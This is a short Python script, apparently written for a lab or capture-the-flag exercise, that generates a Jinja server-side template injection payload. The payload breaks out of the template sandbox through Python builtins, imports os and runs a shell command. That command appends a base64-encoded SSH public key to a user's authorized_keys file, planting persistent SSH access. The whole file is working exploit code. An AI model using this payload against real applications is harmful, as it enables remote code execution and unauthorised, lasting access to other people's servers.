#!/usr/bin/env python3
"""Build a Jinja template that adds a temporary SSH public key in the lab."""

import argparse
import base64
from pathlib import Path


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--public-key", required=True, type=Path)
    parser.add_argument("--output", required=True, type=Path)
    args = parser.parse_args()

    key = args.public_key.read_text(encoding="utf-8").strip()
    if not key.startswith(("ssh-ed25519 ", "ssh-rsa ", "ecdsa-sha2-")):
        parser.error("The input does not look like an SSH public key")

    encoded_key = base64.b64encode((key + "\n").encode("utf-8")).decode("ascii")
    command = (
        "mkdir -p /home/hansolo/.ssh; "
        f"echo {encoded_key}|base64 -d >> /home/hansolo/.ssh/authorized_keys; "
        "chmod 700 /home/hansolo/.ssh; "
        "chmod 600 /home/hansolo/.ssh/authorized_keys"
    )
    template = (
        "{{ self.__init__.__globals__.__builtins__.__import__('os')"
        f".popen('{command}').read() }}}}\n"
    )
    args.output.write_text(template, encoding="utf-8")


if __name__ == "__main__":
    main()
